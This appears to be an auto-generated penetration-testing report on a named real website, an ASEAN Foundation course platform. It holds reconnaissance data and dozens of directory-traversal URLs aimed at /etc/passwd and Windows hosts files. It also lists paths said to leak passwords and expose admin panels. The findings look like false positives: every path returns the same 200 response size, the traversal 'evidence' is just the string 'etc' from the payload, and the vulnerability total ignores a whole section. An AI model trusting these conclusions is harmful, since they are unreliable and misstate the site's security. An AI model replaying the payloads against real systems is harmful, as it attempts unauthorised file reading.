# Penetration Testing Report - ASEAN Foundation Website

## Executive Summary

**Target URL:** https://ada.aseanfoundation.org/course-detail/digital-safety-awareness-cyber-hygiene  
**Test Date:** 2025-08-14T19:33:47.596461  
**Total Vulnerabilities Found:** 57

### Risk Summary
- **Critical:** 0
- **High:** 35
- **Medium:** 22

## Detailed Findings

### 1. Reconnaissance Results
{
  "whois": {
    "registrar": "CV. Rumahweb Indonesia",
    "creation_date": "2001-01-30 08:28:14",
    "expiration_date": "2027-01-30 08:28:14",
    "name_servers": [
      "ns1.aseanfoundation.org",
      "ns2.aseanfoundation.org"
    ]
  },
  "dns_a": [
    "159.223.41.89"
  ],
  "subdomains": [],
  "technology_stack": {
    "server": "Apache",
    "powered_by": "Not specified",
    "framework": null,
    "cms": null,
    "javascript_frameworks": []
  },
  "directories": [
    {
      "path": "/admin",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/api",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/backup",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/config",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/database",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/db",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/files",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/images",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/includes",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/js",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/css",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/uploads",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/temp",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/tmp",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/logs",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/error",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/debug",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/test",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/robots.txt",
      "status_code": 200,
      "size": 24
    },
    {
      "path": "/sitemap.xml",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/.env",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/.git",
      "status_code": 200,
      "size": 129340
    },
    {
      "path": "/.htaccess",
      "status_code": 200,
      "size": 129340
    }
  ],
  "security_headers": {
    "X-Frame-Options": "Not set",
    "X-Content-Type-Options": "Not set",
    "X-XSS-Protection": "Not set",
    "Strict-Transport-Security": "Not set",
    "Content-Security-Policy": "Not set",
    "Referrer-Policy": "Not set"
  }
}

### 2. Vulnerability Assessment
[
  {
    "type": "Directory Traversal",
    "parameter": "file",
    "payload": "../../../etc/passwd",
    "url": "https://ada.aseanfoundation.org/?file=../../../etc/passwd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "file",
    "payload": "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    "url": "https://ada.aseanfoundation.org/?file=..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "file",
    "payload": "....//....//....//etc/passwd",
    "url": "https://ada.aseanfoundation.org/?file=....//....//....//etc/passwd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "file",
    "payload": "..%2F..%2F..%2Fetc%2Fpasswd",
    "url": "https://ada.aseanfoundation.org/?file=..%2F..%2F..%2Fetc%2Fpasswd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "file",
    "payload": "..%252F..%252F..%252Fetc%252Fpasswd",
    "url": "https://ada.aseanfoundation.org/?file=..%252F..%252F..%252Fetc%252Fpasswd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "file",
    "payload": "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
    "url": "https://ada.aseanfoundation.org/?file=..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "file",
    "payload": "..%255c..%255c..%255cwindows%255csystem32%255cdrivers%255cetc%255chosts",
    "url": "https://ada.aseanfoundation.org/?file=..%255c..%255c..%255cwindows%255csystem32%255cdrivers%255cetc%255chosts",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "path",
    "payload": "../../../etc/passwd",
    "url": "https://ada.aseanfoundation.org/?path=../../../etc/passwd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "path",
    "payload": "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    "url": "https://ada.aseanfoundation.org/?path=..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "path",
    "payload": "....//....//....//etc/passwd",
    "url": "https://ada.aseanfoundation.org/?path=....//....//....//etc/passwd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "path",
    "payload": "..%2F..%2F..%2Fetc%2Fpasswd",
    "url": "https://ada.aseanfoundation.org/?path=..%2F..%2F..%2Fetc%2Fpasswd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "path",
    "payload": "..%252F..%252F..%252Fetc%252Fpasswd",
    "url": "https://ada.aseanfoundation.org/?path=..%252F..%252F..%252Fetc%252Fpasswd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "path",
    "payload": "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
    "url": "https://ada.aseanfoundation.org/?path=..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "path",
    "payload": "..%255c..%255c..%255cwindows%255csystem32%255cdrivers%255cetc%255chosts",
    "url": "https://ada.aseanfoundation.org/?path=..%255c..%255c..%255cwindows%255csystem32%255cdrivers%255cetc%255chosts",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "dir",
    "payload": "../../../etc/passwd",
    "url": "https://ada.aseanfoundation.org/?dir=../../../etc/passwd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "dir",
    "payload": "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    "url": "https://ada.aseanfoundation.org/?dir=..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "dir",
    "payload": "....//....//....//etc/passwd",
    "url": "https://ada.aseanfoundation.org/?dir=....//....//....//etc/passwd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "dir",
    "payload": "..%2F..%2F..%2Fetc%2Fpasswd",
    "url": "https://ada.aseanfoundation.org/?dir=..%2F..%2F..%2Fetc%2Fpasswd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "dir",
    "payload": "..%252F..%252F..%252Fetc%252Fpasswd",
    "url": "https://ada.aseanfoundation.org/?dir=..%252F..%252F..%252Fetc%252Fpasswd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "dir",
    "payload": "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
    "url": "https://ada.aseanfoundation.org/?dir=..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "dir",
    "payload": "..%255c..%255c..%255cwindows%255csystem32%255cdrivers%255cetc%255chosts",
    "url": "https://ada.aseanfoundation.org/?dir=..%255c..%255c..%255cwindows%255csystem32%255cdrivers%255cetc%255chosts",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "folder",
    "payload": "../../../etc/passwd",
    "url": "https://ada.aseanfoundation.org/?folder=../../../etc/passwd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "folder",
    "payload": "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    "url": "https://ada.aseanfoundation.org/?folder=..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "folder",
    "payload": "....//....//....//etc/passwd",
    "url": "https://ada.aseanfoundation.org/?folder=....//....//....//etc/passwd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "folder",
    "payload": "..%2F..%2F..%2Fetc%2Fpasswd",
    "url": "https://ada.aseanfoundation.org/?folder=..%2F..%2F..%2Fetc%2Fpasswd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "folder",
    "payload": "..%252F..%252F..%252Fetc%252Fpasswd",
    "url": "https://ada.aseanfoundation.org/?folder=..%252F..%252F..%252Fetc%252Fpasswd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "folder",
    "payload": "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
    "url": "https://ada.aseanfoundation.org/?folder=..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "folder",
    "payload": "..%255c..%255c..%255cwindows%255csystem32%255cdrivers%255cetc%255chosts",
    "url": "https://ada.aseanfoundation.org/?folder=..%255c..%255c..%255cwindows%255csystem32%255cdrivers%255cetc%255chosts",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "include",
    "payload": "../../../etc/passwd",
    "url": "https://ada.aseanfoundation.org/?include=../../../etc/passwd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "include",
    "payload": "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    "url": "https://ada.aseanfoundation.org/?include=..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "include",
    "payload": "....//....//....//etc/passwd",
    "url": "https://ada.aseanfoundation.org/?include=....//....//....//etc/passwd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "include",
    "payload": "..%2F..%2F..%2Fetc%2Fpasswd",
    "url": "https://ada.aseanfoundation.org/?include=..%2F..%2F..%2Fetc%2Fpasswd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "include",
    "payload": "..%252F..%252F..%252Fetc%252Fpasswd",
    "url": "https://ada.aseanfoundation.org/?include=..%252F..%252F..%252Fetc%252Fpasswd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "include",
    "payload": "..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
    "url": "https://ada.aseanfoundation.org/?include=..%c0%af..%c0%af..%c0%afetc%c0%afpasswd",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Directory Traversal",
    "parameter": "include",
    "payload": "..%255c..%255c..%255cwindows%255csystem32%255cdrivers%255cetc%255chosts",
    "url": "https://ada.aseanfoundation.org/?include=..%255c..%255c..%255cwindows%255csystem32%255cdrivers%255cetc%255chosts",
    "evidence": "Sensitive content detected: etc",
    "severity": "High"
  },
  {
    "type": "Information Disclosure",
    "path": "/.env",
    "url": "https://ada.aseanfoundation.org/.env",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/.git/config",
    "url": "https://ada.aseanfoundation.org/.git/config",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/.htaccess",
    "url": "https://ada.aseanfoundation.org/.htaccess",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/sitemap.xml",
    "url": "https://ada.aseanfoundation.org/sitemap.xml",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/error_log",
    "url": "https://ada.aseanfoundation.org/error_log",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/access.log",
    "url": "https://ada.aseanfoundation.org/access.log",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/debug.log",
    "url": "https://ada.aseanfoundation.org/debug.log",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/config.php",
    "url": "https://ada.aseanfoundation.org/config.php",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/config.json",
    "url": "https://ada.aseanfoundation.org/config.json",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/wp-config.php",
    "url": "https://ada.aseanfoundation.org/wp-config.php",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/configuration.php",
    "url": "https://ada.aseanfoundation.org/configuration.php",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/web.config",
    "url": "https://ada.aseanfoundation.org/web.config",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/phpinfo.php",
    "url": "https://ada.aseanfoundation.org/phpinfo.php",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/info.php",
    "url": "https://ada.aseanfoundation.org/info.php",
    "evidence": "Sensitive information found: database",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/test.php",
    "url": "https://ada.aseanfoundation.org/test.php",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/admin",
    "url": "https://ada.aseanfoundation.org/admin",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/administrator",
    "url": "https://ada.aseanfoundation.org/administrator",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/manage",
    "url": "https://ada.aseanfoundation.org/manage",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/management",
    "url": "https://ada.aseanfoundation.org/management",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/console",
    "url": "https://ada.aseanfoundation.org/console",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/phpmyadmin",
    "url": "https://ada.aseanfoundation.org/phpmyadmin",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  },
  {
    "type": "Information Disclosure",
    "path": "/mysql",
    "url": "https://ada.aseanfoundation.org/mysql",
    "evidence": "Sensitive information found: password",
    "severity": "Medium"
  }
]

### 3. Advanced Testing Results
[
  {
    "type": "File Upload Endpoint",
    "path": "/upload",
    "url": "https://ada.aseanfoundation.org/upload",
    "status_code": 200,
    "severity": "Medium"
  },
  {
    "type": "File Upload Endpoint",
    "path": "/file",
    "url": "https://ada.aseanfoundation.org/file",
    "status_code": 200,
    "severity": "Medium"
  },
  {
    "type": "File Upload Endpoint",
    "path": "/attachment",
    "url": "https://ada.aseanfoundation.org/attachment",
    "status_code": 200,
    "severity": "Medium"
  },
  {
    "type": "File Upload Endpoint",
    "path": "/media",
    "url": "https://ada.aseanfoundation.org/media",
    "status_code": 200,
    "severity": "Medium"
  },
  {
    "type": "File Upload Endpoint",
    "path": "/files",
    "url": "https://ada.aseanfoundation.org/files",
    "status_code": 200,
    "severity": "Medium"
  },
  {
    "type": "File Upload Endpoint",
    "path": "/admin/upload",
    "url": "https://ada.aseanfoundation.org/admin/upload",
    "status_code": 200,
    "severity": "Medium"
  },
  {
    "type": "File Upload Endpoint",
    "path": "/api/upload",
    "url": "https://ada.aseanfoundation.org/api/upload",
    "status_code": 200,
    "severity": "Medium"
  },
  {
    "type": "File Upload Endpoint",
    "path": "/user/upload",
    "url": "https://ada.aseanfoundation.org/user/upload",
    "status_code": 200,
    "severity": "Medium"
  },
  {
    "type": "Potential Admin Access",
    "path": "/admin",
    "url": "https://ada.aseanfoundation.org/admin",
    "status_code": 200,
    "severity": "High"
  },
  {
    "type": "Potential Admin Access",
    "path": "/administrator",
    "url": "https://ada.aseanfoundation.org/administrator",
    "status_code": 200,
    "severity": "High"
  },
  {
    "type": "Potential Admin Access",
    "path": "/manage",
    "url": "https://ada.aseanfoundation.org/manage",
    "status_code": 200,
    "severity": "High"
  },
  {
    "type": "Potential Admin Access",
    "path": "/management",
    "url": "https://ada.aseanfoundation.org/management",
    "status_code": 200,
    "severity": "High"
  },
  {
    "type": "Potential Admin Access",
    "path": "/console",
    "url": "https://ada.aseanfoundation.org/console",
    "status_code": 200,
    "severity": "High"
  },
  {
    "type": "Potential Admin Access",
    "path": "/cpanel",
    "url": "https://ada.aseanfoundation.org/cpanel",
    "status_code": 200,
    "severity": "High"
  },
  {
    "type": "Potential Admin Access",
    "path": "/webmin",
    "url": "https://ada.aseanfoundation.org/webmin",
    "status_code": 200,
    "severity": "High"
  },
  {
    "type": "Potential Admin Access",
    "path": "/phpmyadmin",
    "url": "https://ada.aseanfoundation.org/phpmyadmin",
    "status_code": 200,
    "severity": "High"
  },
  {
    "type": "Potential Admin Access",
    "path": "/admin.php",
    "url": "https://ada.aseanfoundation.org/admin.php",
    "status_code": 200,
    "severity": "High"
  },
  {
    "type": "Potential Admin Access",
    "path": "/admin.html",
    "url": "https://ada.aseanfoundation.org/admin.html",
    "status_code": 200,
    "severity": "High"
  },
  {
    "type": "Potential Admin Access",
    "path": "/admin.asp",
    "url": "https://ada.aseanfoundation.org/admin.asp",
    "status_code": 200,
    "severity": "High"
  }
]

## Recommendations

Based on the findings, the following security measures are recommended:

1. **Immediate Actions (Critical/High)**
   - Address all critical and high-severity vulnerabilities
   - Implement proper input validation
   - Enable security headers

2. **Short-term Actions (Medium)**
   - Review and fix medium-severity issues
   - Implement security best practices
   - Conduct security training for developers

3. **Long-term Actions**
   - Establish security development lifecycle
   - Regular security assessments
   - Continuous monitoring and testing

## Conclusion

This penetration testing assessment identified 57 vulnerabilities 
that require attention to improve the security posture of the ASEAN Foundation learning platform.

---
*Report generated by automated penetration testing framework*
